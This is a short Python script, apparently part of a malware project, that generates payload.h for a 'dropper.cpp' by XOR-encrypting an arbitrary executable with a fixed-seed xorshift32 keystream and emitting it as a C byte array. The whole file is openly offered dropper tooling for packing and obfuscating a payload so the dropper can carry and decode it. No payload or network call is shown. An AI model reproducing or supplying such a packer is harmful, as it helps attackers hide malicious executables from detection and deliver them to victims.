
"""Generate payload.h for dropper.cpp from a payload executable.

The dropper carries its payload as a C array XOR-encrypted with the
xorshift32 keystream seeded with 0x12345678 (see decode() in dropper.cpp).

Usage:
  python make_payload.py <payload.exe> [payload.h]
"""
import sys

SEED = 0x12345678
MASK = 0xFFFFFFFF


def keystream(n):
    k = SEED
    for _ in range(n):
        k ^= (k << 13) & MASK
        k ^= k >> 17
        k ^= (k << 5) & MASK
        k &= MASK
        yield k & 0xFF


def main(argv):
    if len(argv) < 2:
        print(__doc__, file=sys.stderr)
        return 1
    src = argv[1]
    dst = argv[2] if len(argv) > 2 else "payload.h"
    data = open(src, "rb").read()
    enc = bytes(b ^ k for b, k in zip(data, keystream(len(data))))
    with open(dst, "w") as f:
        f.write("#pragma once\n\n")
        f.write("static const unsigned char PAYLOAD[] = {\n")
        for i in range(0, len(enc), 16):
            f.write("\t" + ", ".join("0x%02X" % b for b in enc[i:i + 16]) + ",\n")
        f.write("};\n\n#define PAYLOAD_LEN %d\n" % len(enc))
    print("%s -> %s (%d bytes)" % (src, dst, len(enc)))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
